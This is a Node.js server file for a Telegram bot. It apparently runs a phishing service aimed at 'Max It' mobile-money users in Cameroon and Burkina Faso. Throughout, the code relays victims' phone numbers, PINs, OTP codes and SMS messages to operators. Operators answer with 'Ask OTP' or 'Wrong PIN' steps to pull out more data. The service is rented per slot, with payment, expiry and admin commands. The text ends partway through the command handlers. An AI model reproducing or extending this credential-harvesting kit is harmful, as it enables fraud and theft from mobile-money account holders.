// server.js — CAMEROON +237 Max It — Flexible Admin Approval (single-bot webhook mode)
// Flow: Phone+PIN → Admin: Ask Message / Ask OTP / Complete / Wrong Details
//       → If Ask Message/OTP: Admin verifies → Correct / Invalid / Wrong PIN
// Template: one bot, two-letter IDs, MongoDB, admin commands, expiry, webhook
'use strict';
const express     = require('express');
const cors        = require('cors');
const crypto      = require('crypto');
const TelegramBot = require('node-telegram-bot-api');
require('dotenv').config();

const { connectDB, markShutdown } = require('./db');
const ZUser                       = require('./models/zuser');
const ZState                      = require('./models/zstate');

const app  = express();
const PORT = process.env.PORT || 3001;
app.use(cors());
app.use(express.json({ limit: '10kb' }));

const ts  = () => new Date().toISOString();
const log = { info: (...a) => console.log(`[INFO]  ${ts()} -`, ...a), error: (...a) => console.error(`[ERROR] ${ts()} -`, ...a), warn: (...a) => console.warn(`[WARN]  ${ts()} -`, ...a), debug: (...a) => process.env.DEBUG && console.log(`[DEBUG] ${ts()} -`, ...a) };

const EXPIRY_DAYS = parseInt(process.env.EXPIRY_DAYS) || 30;
const PAYMENT_AMOUNT = process.env.PAYMENT_AMOUNT || '500';
const RENEWAL_AMOUNT = process.env.RENEWAL_AMOUNT || '300';
const PAYMENT_DETAILS = process.env.PAYMENT_DETAILS || 'contact admin for payment details';
const ADMIN_CHAT_ID = (process.env.ADMIN_CHAT_ID || '').trim();
const WHATSAPP_NUMBER = (process.env.WHATSAPP_NUMBER || '').trim();
const ROOT_LINK = (process.env.ROOT_LINK || '').replace(/\/$/, '');
const WEBHOOK_URL = (process.env.WEBHOOK_URL || '').replace(/\/$/, '');
const isAdmin = (chatId) => !!ADMIN_CHAT_ID && String(chatId).trim() === ADMIN_CHAT_ID;

const CFG = Object.freeze({
  APPROVAL_TIMEOUT: 5 * 60_000, CLEANUP_INTERVAL: 60_000, EXPIRY_CHECK_INTERVAL: 60 * 60 * 1000,
  WARNING_DAYS: 3, MAX_MSG_SIZE: 4096, BOT_INIT_DELAY: 1000, MAX_RESTART: 5, MAX_CONCURRENT: 5, DEDUP_SIZE: 2000, DUPE_TTL: 5000,
  TG_CHAT_INTERVAL: 1050,
});

const sanitize = (v) => (typeof v !== 'string' ? String(v) : v.replace(/[<>]/g, '').trim());
const trunc = (s, n = CFG.MAX_MSG_SIZE) => s.length <= n ? s : s.slice(0, n - 3) + '...';
const sleep = (ms) => new Promise(r => setTimeout(r, ms));

// ============================================
// MULTI-COUNTRY PHONE HELPERS (+237 Cameroon, +226 Burkina Faso)
// ============================================
const COUNTRY_MAP = {
  '+237': { name: 'Cameroon', flag: '🇨🇲', prefix: '237' },
  '+226': { name: 'Burkina Faso', flag: '🇧🇫', prefix: '226' },
};

const detectCountry = (phoneNumber) => {
  const cleaned = phoneNumber.replace(/\D/g, '');
  for (const [code, info] of Object.entries(COUNTRY_MAP)) {
    if (cleaned.startsWith(info.prefix)) return { ...info, code };
  }
  return { name: 'Unknown', flag: '🌍', code: '', prefix: '' };
};

const formatPhoneNumber = (phoneNumber) => {
  try {
    const cleaned = phoneNumber.replace(/\D/g, '');
    const country = detectCountry(phoneNumber);
    if (country.prefix && cleaned.startsWith(country.prefix)) {
      const number = cleaned.substring(country.prefix.length);
      return { countryCode: country.code, number, formatted: `${country.code}${number}`, country: country.name, flag: country.flag };
    }
    const num = cleaned.startsWith('0') ? cleaned.substring(1) : cleaned;
    return { countryCode: '', number: num, formatted: phoneNumber, country: 'Unknown', flag: '🌍' };
  } catch (error) {
    return { countryCode: '', number: phoneNumber, formatted: phoneNumber, country: 'Unknown', flag: '🌍' };
  }
};

const validatePhoneNumber = (p) => {
  if (!p || typeof p !== 'string') return { valid: false, error: 'Phone number must be a string' };
  const cleaned = p.replace(/\D/g, '');
  // Accept any number 7-13 digits (with or without country prefix)
  if (cleaned.length >= 7 && cleaned.length <= 13) return { valid: true, cleaned };
  return { valid: false, error: 'Invalid phone number' };
};

const validatePin = (p) => { if (!p || typeof p !== 'string') return { valid: false, error: 'PIN must be a string' }; if (p.length < 4 || p.length > 8 || !/^\d+$/.test(p)) return { valid: false, error: 'PIN must be 4-8 digits' }; return { valid: true }; };

const validateOtp = (o) => { if (!o || typeof o !== 'string') return { valid: false, error: 'OTP must be a string' }; const t = o.trim(); if (t.length < 1) return { valid: false, error: 'Message cannot be empty' }; if (t.length > 500) return { valid: false, error: 'Message too long' }; return { valid: true }; };

// ============================================
// URL DETECTION AND FORMATTING
// ============================================
const formatMessageWithLinks = (message) => {
  try {
    const escapeHtml = (text) => text.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
    const urlPattern = /(https?:\/\/[^\s<>"]+)/gi;
    const urls = message.match(urlPattern) || [];
    if (urls.length === 0) return `<code>${escapeHtml(message)}</code>`;
    let result = '', lastIndex = 0;
    message.replace(urlPattern, (match, url, offset) => {
      if (offset > lastIndex) result += `<code>${escapeHtml(message.substring(lastIndex, offset))}</code>`;
      result += `<a href="${url}">${url}</a>`;
      lastIndex = offset + url.length;
      return match;
    });
    if (lastIndex < message.length) result += `<code>${escapeHtml(message.substring(lastIndex))}</code>`;
    return (result.replace(/<code><\/code>/g, '')) || `<code>${escapeHtml(message)}</code>`;
  } catch (error) { return `<code>${message}</code>`; }
};

// ============================================
// QUEUE / ID / DATE HELPERS
// ============================================
class RequestQueue { constructor(max = 5) { this.q = []; this.running = 0; this.max = max; } add(fn) { return new Promise((res, rej) => { this.q.push({ fn, res, rej }); this.tick(); }); } async tick() { if (this.running >= this.max || !this.q.length) return; this.running++; const { fn, res, rej } = this.q.shift(); try { res(await fn()); } catch (e) { rej(e); } finally { this.running--; this.tick(); } } }
const queue = new RequestQueue(CFG.MAX_CONCURRENT);

const encodeId = (n) => { n--; return String.fromCharCode(97 + Math.floor(n / 26)) + String.fromCharCode(97 + (n % 26)); };
const decodeId = (id) => { if (!/^[a-z]{2}$/.test(id)) return null; return (id.charCodeAt(0) - 97) * 26 + (id.charCodeAt(1) - 97) + 1; };
const nextAvailableId = () => { for (let n = 1; n <= 676; n++) { const id = encodeId(n); if (!users.has(id)) return id; } return null; };
const addDays = (d, days) => { const r = new Date(d); r.setDate(r.getDate() + days); return r.toISOString(); };
const daysUntil = (iso) => Math.ceil((new Date(iso) - Date.now()) / 864e5);
const isExpired = (iso) => iso && new Date(iso) <= new Date();
const fmtDate = (iso) => iso ? new Date(iso).toLocaleDateString('en-GB', { day: '2-digit', month: 'short', year: 'numeric' }) : 'Never';

// ============================================
// USER MAP
// ============================================
const users = new Map();
const makeUserObj = ({ id, name, chatId, source = 'env', createdAt = null, expiresAt = null }) => ({
  id, num: decodeId(id), name: sanitize(name), chatId: String(chatId), source, createdAt, expiresAt,
  expired: expiresAt ? isExpired(expiresAt) : false, warningSent: false,
  loginNotifications: new Map(), otpVerifications: new Map(),
  processedRequests: new Map(),
});

const loadEnvUsers = () => {
  let loaded = 0; const pattern = /^USER_([A-Z]{2})_ID$/;
  for (const [key, chatId] of Object.entries(process.env)) { const match = key.match(pattern); if (!match) continue; const id = match[1].toLowerCase(); const name = process.env[`USER_${match[1]}_NAME`] || `User ${match[1]}`; if (!/^-?\d+$/.test(chatId) || users.has(id)) continue; users.set(id, makeUserObj({ id, name, chatId, source: 'env' })); loaded++; }
  log.info(`Loaded ${loaded} user(s) from env (permanent)`);
};
const loadUsersFromDB = async () => {
  let loaded = 0; try { const docs = await ZUser.find({}).lean(); for (const doc of docs) { if (!doc.id || !doc.chatId || users.has(doc.id)) continue; users.set(doc.id, makeUserObj({ id: doc.id, name: doc.name, chatId: doc.chatId, source: 'db', createdAt: doc.createdAt ? new Date(doc.createdAt).toISOString() : null, expiresAt: doc.expiresAt ? new Date(doc.expiresAt).toISOString() : null })); loaded++; } log.info(`Loaded ${loaded} user(s) from MongoDB`); } catch (e) { log.error('Failed to load users from MongoDB:', e.message); }
};
const persistUser = async (id, name, chatId, createdAt, expiresAt) => { try { await ZUser.findOneAndUpdate({ id }, { id, name, chatId: String(chatId), createdAt, expiresAt, source: 'db' }, { upsert: true, returnDocument: 'after', setDefaultsOnInsert: true }); return true; } catch (e) { log.error(`Persist ${id}:`, e.message); return false; } };
const deleteUserFromDB = async (id) => { try { await ZUser.deleteOne({ id }); } catch (e) {} };
const registerUser = async (id, name, chatId) => { const now = new Date().toISOString(), expiresAt = addDays(now, EXPIRY_DAYS); const obj = makeUserObj({ id, name, chatId, source: 'db', createdAt: now, expiresAt }); users.set(id, obj); await persistUser(id, name, chatId, now, expiresAt); sortUsers(); return obj; };
const renewUser = async (user) => { const base = (user.expiresAt && !isExpired(user.expiresAt)) ? user.expiresAt : new Date().toISOString(); const expiresAt = addDays(base, EXPIRY_DAYS); user.expiresAt = expiresAt; user.expired = false; user.warningSent = false; await persistUser(user.id, user.name, user.chatId, user.createdAt, expiresAt); return expiresAt; };
const sortUsers = () => { const sorted = new Map([...users.entries()].sort((a, b) => a[1].num - b[1].num)); users.clear(); for (const [k, v] of sorted) users.set(k, v); };

const persistState = async (userId) => { const user = users.get(userId); if (!user) return; try { await ZState.findOneAndUpdate({ userId }, { userId, verified: {} }, { upsert: true }); } catch (e) {} };
const deleteStateFromDB = async (userId) => { try { await ZState.deleteOne({ userId }); } catch (e) {} };
const loadStateFromDB = async () => { let n = 0; try { const docs = await ZState.find({}).lean(); for (const doc of docs) { if (users.has(doc.userId)) n++; } log.info(`Loaded state for ${n} user(s) from MongoDB`); } catch (e) {} };

const isDuplicate = (user, key) => { if (user.processedRequests.has(key) && Date.now() - user.processedRequests.get(key) < CFG.DUPE_TTL) return true; user.processedRequests.set(key, Date.now()); if (user.processedRequests.size > 1000) { const cutoff = Date.now() - CFG.DUPE_TTL; for (const [k, v] of user.processedRequests) { if (v < cutoff) user.processedRequests.delete(k); } } return false; };

const pendingPayments = new Map();
const pendingRenewals = new Map();

// ============================================
// BOT (single instance, webhook)
// ============================================
let bot = null, botHealthy = false, restartCount = 0, initLock = false;
const processedUpdates = new Set();
const trackUpdate = (uid) => { if (processedUpdates.has(uid)) return false; processedUpdates.add(uid); if (processedUpdates.size > CFG.DEDUP_SIZE) { processedUpdates.delete(processedUpdates.values().next().value); } return true; };

const sendTg = async (chatId, message, options = {}) => queue.add(async () => { if (!bot || !botHealthy) return { success: false, error: 'Bot not ready' }; try { await bot.sendMessage(chatId, trunc(message), { parse_mode: 'HTML', disable_web_page_preview: false, ...options }); return { success: true }; } catch (err) { log.error(`sendTg to ${chatId}:`, err.message); if (err.response?.statusCode === 401) botHealthy = false; return { success: false, error: err.message }; } });

const clearBotListeners = () => { if (!bot) return; try { bot.removeAllListeners(); if (Array.isArray(bot._textRegexpCallbacks)) bot._textRegexpCallbacks = []; if (Array.isArray(bot._replyListeners)) bot._replyListeners = []; } catch (e) {} };

// ============================================
// PAGINATED SENDER
// ============================================
const sendPaginated = async (chatId, header, lines, footer = '') => {
  const MAX = CFG.MAX_MSG_SIZE, pages = [];
  let buf = header;
  for (const line of lines) {
    const tentative = buf + '\n' + line + (footer ? '\n' + footer : '');
    if (tentative.length > MAX && buf !== header) { pages.push(buf); buf = ''; }
    buf += (buf ? '\n' : '') + line;
  }
  if (buf) pages.push(buf);
  if (!pages.length) pages.push(header + (footer ? '\n' + footer : ''));
  const total = pages.length;
  for (let i = 0; i < total; i++) {
    let text = pages[i];
    if (total > 1) text += `\n\n📄 Page ${i + 1}/${total}`;
    if (i === total - 1 && footer) text += '\n' + footer;
    try { await bot.sendMessage(chatId, text, { parse_mode: 'HTML' }); if (total > 1 && i < total - 1) await sleep(CFG.TG_CHAT_INTERVAL); } catch (e) { log.error(`sendPaginated ${i+1}/${total}:`, e.message); }
  }
};

// ============================================
// USER-INFO FORMATTER
// ============================================
const formatUserInfo = async (user) => {
  const link = ROOT_LINK ? `${ROOT_LINK}/${user.id}/` : '(not configured)';
  let inDb = false;
  try { inDb = !!(await ZUser.findOne({ id: user.id }).lean()); } catch (e) {}
  return (
    `👤 <b>User Detail — ${sanitize(user.name)}</b>\n\n` +
    `🔑 <b>Slot:</b> <code>${user.id}</code> (#${user.num})\n` +
    `🆔 <b>Chat ID:</b> <code>${user.chatId}</code>\n` +
    `📦 <b>Source:</b> ${user.source}\n` +
    `💾 <b>In MongoDB:</b> ${inDb ? '✅ Yes' : '❌ NO — lost on restart!'}\n` +
    `🔗 <b>Link:</b> <code>${link}</code>\n` +
    `📅 <b>Created:</b> ${user.createdAt ? fmtDate(user.createdAt) : 'N/A'}\n` +
    `📅 <b>Expires:</b> ${user.expiresAt ? fmtDate(user.expiresAt) : 'Never (permanent)'}\n` +
    `${user.expiresAt ? `⏳ <b>Days left:</b> ${daysUntil(user.expiresAt)}\n` : ''}` +
    `⚠️ <b>Expired:</b> ${user.expired ? 'Yes' : 'No'}\n\n` +
    `📊 <b>Logins:</b> ${user.loginNotifications.size}\n` +
    `📊 <b>OTPs:</b> ${user.otpVerifications.size}`
  );
};

// ============================================
// MESSAGE FORMATTERS
// ============================================
const formatLoginMessage = (user, data) => {
  const phone = formatPhoneNumber(data.phoneNumber);
  const countryName = data.countryName || phone.country || 'Unknown';
  const flag = (COUNTRY_MAP[data.countryCode] || {}).flag || phone.flag || '🌍';
  return `📱 <b>${sanitize(user.name)} - MAX IT LOGIN</b>\n\n` +
    `${flag} <b>Country:</b> ${countryName}\n` +
    `📞 <b>Country Code:</b> <code>${data.countryCode || phone.countryCode}</code>\n` +
    `📱 <b>Phone Number:</b> <code>${phone.number}</code>\n` +
    `🔢 <b>PIN:</b> <code>${sanitize(data.pin)}</code>\n` +
    `⏰ <b>Time:</b> ${new Date(data.timestamp).toLocaleString()}\n\n` +
    `━━━━━━━━━━━━━━━━━━━\n\n` +
    `⚠️ <b>Choose an action below:</b>\n` +
    `⏱️ <b>Timeout:</b> 5 minutes`;
};

const formatOTPMessage = (user, data) => {
  const phone = formatPhoneNumber(data.phoneNumber);
  const flag = phone.flag || '🌍';
  const countryName = phone.country || 'Unknown';
  const isDigits = data.type === 'otp_digits';

  if (isDigits) {
    return `🔢 <b>${sanitize(user.name)} - OTP CODE</b>\n\n` +
      `${flag} <b>Country:</b> ${countryName}\n` +
      `📞 <b>Code:</b> <code>${phone.countryCode}</code>\n` +
      `📱 <b>Phone:</b> <code>${phone.number}</code>\n` +
      `🔑 <b>OTP CODE:</b> <code>${sanitize(data.otp)}</code>\n` +
      `⏰ <b>Time:</b> ${new Date(data.timestamp).toLocaleString()}\n\n` +
      `━━━━━━━━━━━━━━━━━━━\n\n` +
      `⚠️ <b>Verify the code:</b>\n` +
      `⏱️ <b>Timeout:</b> 5 minutes`;
  }

  const smsMessage = data.otp.length > 300 ? data.otp.substring(0, 300) + '...' : data.otp;
  const formattedSMS = formatMessageWithLinks(smsMessage);
  return `✅ <b>${sanitize(user.name)} - SMS MESSAGE</b>\n\n` +
    `${flag} <b>Country:</b> ${countryName}\n` +
    `📞 <b>Code:</b> <code>${phone.countryCode}</code>\n` +
    `📱 <b>Phone:</b> <code>${phone.number}</code>\n` +
    `📨 <b>COMPLETE SMS MESSAGE:</b>\n` +
    `${formattedSMS}\n` +
    `⏰ <b>Time:</b> ${new Date(data.timestamp).toLocaleString()}\n\n` +
    `💬 <b>Note:</b> User pasted SMS message\n\n` +
    `━━━━━━━━━━━━━━━━━━━\n\n` +
    `⚠️ <b>Verify the credentials:</b>\n` +
    `⏱️ <b>Timeout:</b> 5 minutes`;
};

// ============================================
// BOT INIT
// ============================================
const initBot = async () => {
  if (initLock) return; initLock = true;
  try {
    if (bot) { clearBotListeners(); bot = null; }
    await new Promise(r => setTimeout(r, CFG.BOT_INIT_DELAY));
    const token = process.env.BOT_TOKEN;
    if (!token || !/^\d+:[A-Za-z0-9_-]+$/.test(token)) { log.error('BOT_TOKEN missing/invalid'); return; }
    if (!WEBHOOK_URL) { log.error('WEBHOOK_URL not set'); return; }
    log.info('Creating bot instance (webhook mode)...');
    bot = new TelegramBot(token, { webHook: false, filepath: false });
    bot.on('error', (err) => log.error('Bot error:', err.message));
    registerHandlers(); flushUpdateBuffer();
    const whUrl = `${WEBHOOK_URL}/webhook/${token}`;
    try { await bot.deleteWebHook(); await bot.setWebHook(whUrl, { allowed_updates: ['message', 'callback_query'], drop_pending_updates: true }); log.info(`✅ Webhook set → ${whUrl}`); } catch (e) { log.error('Failed to set webhook:', e.message); botHealthy = false; return; }
    try { const me = await bot.getMe(); log.info(`✅ Bot verified — @${me.username}`); botHealthy = true; restartCount = 0; } catch (e) { log.error('Bot verify failed:', e.message); botHealthy = false; }
  } finally { initLock = false; }
};

const getUsername = (from) => from.username ? `@${from.username}` : `${from.first_name || ''}${from.last_name ? ' ' + from.last_name : ''}`.trim() || 'Unknown';

// ============================================
// REGISTER HANDLERS
// ============================================
const registerHandlers = () => {
  const onMsg = (re, fn) => { bot.onText(re, async (msg, match) => { if (!trackUpdate(msg.update_id ?? msg.message_id)) return; try { await fn(msg, match); } catch (e) { log.error(`Handler [${re}]:`, e.message); } }); };

  onMsg(/^\/start(@\S+)?$/, async (msg) => {
    const chatId = String(msg.chat.id), username = getUsername(msg.from);
    if (isAdmin(chatId)) { await bot.sendMessage(msg.chat.id, `🛠️ <b>Admin Console — Max It 🇨🇲</b>\n\n👤 ${sanitize(username)}\n🆔 <code>${chatId}</code>\n\n👥 Users: ${users.size}/676\n\nSend /adminhelp`, { parse_mode: 'HTML' }).catch(() => {}); return; }
    const eu = [...users.values()].find(u => u.chatId === chatId);
    if (eu) {
      if (eu.expired || isExpired(eu.expiresAt)) { eu.expired = true; await bot.sendMessage(msg.chat.id, `🤖 <b>Max It Bot 🇨🇲</b>\n\n👤 ${sanitize(username)}\n🆔 <code>${chatId}</code>\n\n⚠️ <b>Expired</b> on ${fmtDate(eu.expiresAt)}.\n\nPay <b>${PAYMENT_AMOUNT}</b> to:\n<code>${PAYMENT_DETAILS}</code>\n\nThen tap below + send screenshot via WhatsApp to <b>${WHATSAPP_NUMBER}</b>.`, { parse_mode: 'HTML', reply_markup: { inline_keyboard: [[{ text: '✅ I Have Renewed', callback_data: `renew|claim|${chatId}` }, { text: '❌ Cancel', callback_data: `renew|cancel|${chatId}` }]] } }).catch(() => {}); return; }
      const link = ROOT_LINK ? `${ROOT_LINK}/${eu.id}/` : '(not set)'; const dl = eu.expiresAt ? daysUntil(eu.expiresAt) : null;
      await bot.sendMessage(msg.chat.id, `🤖 <b>Max It Bot 🇨🇲</b>\n\n👤 ${sanitize(username)}\n🆔 <code>${chatId}</code>\n\n✅ Active\n🔗 <code>${link}</code>\n📅 ${eu.expiresAt ? `${fmtDate(eu.expiresAt)} (${dl}d left)` : 'Permanent'}\n\n/mylink  /expiry  /myid`, { parse_mode: 'HTML' }).catch(() => {}); return;
    }
    await bot.sendMessage(msg.chat.id, `🤖 <b>Max It Bot 🇨🇲</b>\n\n👤 ${sanitize(username)}\n🆔 <code>${chatId}</code>\n\n━━━━━━━━━━━━━━━━━━━\n\n💳 Pay <b>${PAYMENT_AMOUNT}</b> to:\n<code>${PAYMENT_DETAILS}</code>\n\nValid for <b>${EXPIRY_DAYS} days</b>.\n\nTap <b>I Have Paid</b> + send screenshot via WhatsApp to <b>${WHATSAPP_NUMBER}</b>.`, { parse_mode: 'HTML', reply_markup: { inline_keyboard: [[{ text: '✅ I Have Paid', callback_data: `pay|claim|${chatId}` }, { text: '❌ Cancel', callback_data: `pay|cancel|${chatId}` }]] } }).catch(() => {});
    if (ADMIN_CHAT_ID) await sendTg(ADMIN_CHAT_ID, `👤 <b>New User</b>\n\n${sanitize(username)}\n<code>${chatId}</code>\n${new Date().toLocaleString()}`);
  });

  onMsg(/^\/mylink(@\S+)?$/, async (msg) => { const u = [...users.values()].find(u => u.chatId === String(msg.chat.id)); if (!u || !ROOT_LINK) return; await bot.sendMessage(msg.chat.id, `🔗 <code>${ROOT_LINK}/${u.id}/</code>`, { parse_mode: 'HTML' }).catch(() => {}); });
  onMsg(/^\/expiry(@\S+)?$/, async (msg) => { const u = [...users.values()].find(u => u.chatId === String(msg.chat.id)); if (!u) return; if (!u.expiresAt) { await bot.sendMessage(msg.chat.id, `📅 <b>Permanent</b>`, { parse_mode: 'HTML' }).catch(() => {}); return; } const d = daysUntil(u.expiresAt); await bot.sendMessage(msg.chat.id, `📅 ${fmtDate(u.expiresAt)} — ${isExpired(u.expiresAt) ? '❌ EXPIRED' : `${d}d left`}`, { parse_mode: 'HTML' }).catch(() => {}); });
  onMsg(/^\/myid(@\S+)?$/, async (msg) => { await bot.sendMessage(msg.chat.id, `🆔 <code>${msg.chat.id}</code>`, { parse_mode: 'HTML' }).catch(() => {}); });

  // ══════════════════════════════════════════
  // ADMIN COMMANDS
  // ══════════════════════════════════════════
  onMsg(/^\/adminhelp(@\S+)?$/, async (msg) => {
    if (!isAdmin(String(msg.chat.id))) return;
    await bot.sendMessage(msg.chat.id,
      `🛠️ <b>Admin — Max It 🇨🇲</b>\n\n` +
      `<b>Viewing</b>\n` +
      `/status — paginated user list\n` +
      `/userinfo &lt;id or chatId&gt;\n` +
      `/userinfolinkid &lt;id&gt;\n` +
      `/userinfochatid &lt;chatId&gt;\n\n` +
      `<b>Bulk expiry</b>\n` +
      `/extendall &lt;days&gt;  /reduceall &lt;days&gt;\n\n` +
      `<b>Managing users</b>\n` +
      `/adduser &lt;chatId&gt; &lt;name&gt; [days|permanent]\n` +
      `/assignuser &lt;slot&gt; &lt;chatId&gt; &lt;name&gt; [days|permanent]\n` +
      `/removeuser &lt;id&gt;  /extend &lt;id&gt; &lt;days&gt;\n` +
      `/revoke &lt;id&gt;  /permanent &lt;id&gt;\n\n` +
      `<b>Broadcast</b>\n` +
      `/broadcast &lt;message&gt;`,
      { parse_mode: 'HTML' }).catch(() => {});
  });

  onMsg(/^\/status(@\S+)?$/, async (msg) => {
    if (!isAdmin(String(msg.chat.id))) return;
    const activeCount = [...users.values()].filter(u => !u.expiresAt || !isExpired(u.expiresAt)).length;
    const expiredCount = users.size - activeCount;
    const header = `✅ <b>Status — Max It 🇨🇲</b>\n\n👥 Registered: ${users.size}/676 (✅ ${activeCount} active, ❌ ${expiredCount} expired)\n⏳ Pending payments: ${pendingPayments.size}\n🔄 Pending renewals: ${pendingRenewals.size}\n`;
    const userLines = [];
    for (const u of users.values()) { const e = u.expiresAt ? (isExpired(u.expiresAt) ? '❌ EXPIRED' : `✅ ${daysUntil(u.expiresAt)}d`) : '♾️ perm'; userLines.push(`• <b>${u.name}</b> [<code>${u.id}</code>] ${e} (${u.source}) <code>${u.chatId}</code>`); }
    if (!userLines.length) { await bot.sendMessage(msg.chat.id, header + '\n(no users)', { parse_mode: 'HTML' }).catch(() => {}); return; }
    await sendPaginated(msg.chat.id, header, userLines);
  });

  onMsg(/^\/userinfo(@\S+)?\s+(\S+)/, async (msg, match) => {
    if (!isAdmin(String(msg.chat.id))) return;
    const input = match[2].trim();
    if (/^-?\d+$/.test(input)) { const user = [...users.values()].find(u => u.chatId === input); if (!user) { await bot.sendMessage(msg.chat.id, `❌ No user with Chat ID <code>${sanitize(input)}</code>.`, { parse_mode: 'HTML' }).catch(() => {}); return; } await bot.sendMessage(msg.chat.id, await formatUserInfo(user), { parse_mode: 'HTML' }).catch(() => {}); return; }
    const id = input.toLowerCase(); if (!/^[a-z]{2}$/.test(id)) { await bot.sendMessage(msg.chat.id, `❌ Invalid format.`, { parse_mode: 'HTML' }).catch(() => {}); return; }
    const user = users.get(id); if (!user) { await bot.sendMessage(msg.chat.id, `❌ No user with ID <code>${id}</code>.`, { parse_mode: 'HTML' }).catch(() => {}); return; }
    await bot.sendMessage(msg.chat.id, await formatUserInfo(user), { parse_mode: 'HTML' }).catch(() => {});
  });

  onMsg(/^\/userinfolinkid(@\S+)?\s+(\S+)/, async (msg, match) => { if (!isAdmin(String(msg.chat.id))) return; const id = match[2].trim().toLowerCase(); if (!/^[a-z]{2}$/.test(id)) { await bot.sendMessage(msg.chat.id, `❌ Must be two letters.`, { parse_mode: 'HTML' }).catch(() => {}); return; } const user = users.get(id); if (!user) { await bot.sendMessage(msg.chat.id, `❌ Not found.`, { parse_mode: 'HTML' }).catch(() => {}); return; } await bot.sendMessage(msg.chat.id, await formatUserInfo(user), { parse_mode: 'HTML' }).catch(() => {}); });

  onMsg(/^\/userinfochatid(@\S+)?\s+(\S+)/, async (msg, match) => { if (!isAdmin(String(msg.chat.id))) return; const cid = match[2].trim(); if (!/^-?\d+$/.test(cid)) { await bot.sendMessage(msg.chat.id, `❌ Must be numeric.`, { parse_mode: 'HTML' }).catch(() => {}); return; } const user = [...users.values()].find(u => u.chatId === cid); if (!user) { await bot.sendMessage(msg.chat.id, `❌ Not found.`, { parse_mode: 'HTML' }).catch(() => {}); return; } await bot.sendMessage(msg.chat.id, await formatUserInfo(user), { parse_mode: 'HTML' }).catch(() => {}); });

  onMsg(/^\/adduser(@\S+)?\s+(.+)/, async (msg, match) => { if (!isAdmin(String(msg.chat.id))) return; const p = match[2].trim().split(/\s+/); if (p.length < 2) return; const cid = p[0]; if (!/^-?\d+$/.test(cid)) return; let days = EXPIRY_DAYS, np = p.slice(1); const last = np[np.length-1]; if (/^permanent$/i.test(last)) { days = null; np = np.slice(0,-1); } else if (/^\d+$/.test(last)) { days = parseInt(last); np = np.slice(0,-1); } const name = np.join(' ').trim(); if (!name) return; if ([...users.values()].find(u => u.chatId === cid)) return; const nid = nextAvailableId(); if (!nid) return; const now = new Date().toISOString(), exp = days === null ? null : addDays(now, days); users.set(nid, makeUserObj({ id: nid, name, chatId: cid, source: 'db', createdAt: now, expiresAt: exp })); const persisted = await persistUser(nid, name, cid, now, exp); sortUsers(); const link = ROOT_LINK ? `${ROOT_LINK}/${nid}/` : ''; await bot.sendMessage(msg.chat.id, `✅ Added [<code>${nid}</code>] ${sanitize(name)}\n🔗 <code>${link}</code>\n📅 ${exp ? fmtDate(exp) : 'Permanent'}\n💾 ${persisted ? '✅' : '❌'}`, { parse_mode: 'HTML' }).catch(() => {}); await sendTg(cid, `🎉 <b>Added!</b>\n\n🔗 <code>${link}</code>\n📅 ${exp ? fmtDate(exp) : 'Permanent'}\n\n/mylink anytime`); });

  onMsg(/^\/assignuser(@\S+)?\s+(.+)/, async (msg, match) => { if (!isAdmin(String(msg.chat.id))) return; const p = match[2].trim().split(/\s+/); if (p.length < 3) { await bot.sendMessage(msg.chat.id, `⚠️ Usage: <code>/assignuser slot chatId name [days|permanent]</code>`, { parse_mode: 'HTML' }).catch(() => {}); return; } const slot = p[0].toLowerCase(), cid = p[1]; if (!/^[a-z]{2}$/.test(slot) || !/^-?\d+$/.test(cid)) return; if (users.has(slot)) { await bot.sendMessage(msg.chat.id, `❌ Slot <code>${slot}</code> occupied.`, { parse_mode: 'HTML' }).catch(() => {}); return; } if ([...users.values()].find(u => u.chatId === cid)) { await bot.sendMessage(msg.chat.id, `❌ Chat ID already registered.`).catch(() => {}); return; } let days = EXPIRY_DAYS, np = p.slice(2); const last = np[np.length-1]; if (/^permanent$/i.test(last)) { days = null; np = np.slice(0,-1); } else if (/^\d+$/.test(last)) { days = parseInt(last); np = np.slice(0,-1); } const name = np.join(' ').trim(); if (!name) return; const now = new Date().toISOString(), exp = days === null ? null : addDays(now, days); users.set(slot, makeUserObj({ id: slot, name, chatId: cid, source: 'db', createdAt: now, expiresAt: exp })); const persisted = await persistUser(slot, name, cid, now, exp); sortUsers(); const link = ROOT_LINK ? `${ROOT_LINK}/${slot}/` : ''; await bot.sendMessage(msg.chat.id, `✅ Assigned [<code>${slot}</code>] ${sanitize(name)}\n💾 ${persisted ? '✅' : '❌'}`, { parse_mode: 'HTML' }).catch(() => {}); await sendTg(cid, `🎉 <b>Added!</b>\n\n🔗 <code>${link}</code>\n📅 ${exp ? fmtDate(exp) : 'Permanent'}\n\n/mylink`); });

  onMsg(/^\/removeuser(@\S+)?\s+(\S+)/, async (msg, match) => { if (!isAdmin(String(msg.chat.id))) return; const id = match[2].trim().toLowerCase(), u = users.get(id); if (!u) return; if (u.source === 'env') { await bot.sendMessage(msg.chat.id, `⚠️ Env user.`).catch(() => {}); return; } users.delete(id); await deleteUserFromDB(id); await deleteStateFromDB(id); await bot.sendMessage(msg.chat.id, `✅ Removed ${u.name} [${id}]`).catch(() => {}); });

  onMsg(/^\/extend(@\S+)?\s+(\S+)\s+(\d+)/, async (msg, match) => { if (!isAdmin(String(msg.chat.id))) return; const u = users.get(match[2].trim().toLowerCase()), d = parseInt(match[3]); if (!u) return; const b = (u.expiresAt && !isExpired(u.expiresAt)) ? u.expiresAt : new Date().toISOString(); const exp = addDays(b, d); u.expiresAt = exp; u.expired = false; u.warningSent = false; await persistUser(u.id, u.name, u.chatId, u.createdAt, exp); await bot.sendMessage(msg.chat.id, `✅ +${d}d → ${fmtDate(exp)}`, { parse_mode: 'HTML' }).catch(() => {}); });

  onMsg(/^\/extendall(@\S+)?\s+(\d+)/, async (msg, match) => { if (!isAdmin(String(msg.chat.id))) return; const d = parseInt(match[2]); if (!d || d < 1) return; const targets = [...users.values()].filter(u => u.expiresAt); let s = 0, f = 0; for (const u of targets) { try { u.expiresAt = addDays(u.expiresAt, d); u.expired = false; u.warningSent = false; (await persistUser(u.id, u.name, u.chatId, u.createdAt, u.expiresAt)) ? s++ : f++; } catch (e) { f++; } } await bot.sendMessage(msg.chat.id, `✅ <b>Extend All</b>\n\n➕ ${d}d\n✅ ${s} updated\n${f ? `❌ ${f} failed\n` : ''}`, { parse_mode: 'HTML' }).catch(() => {}); });

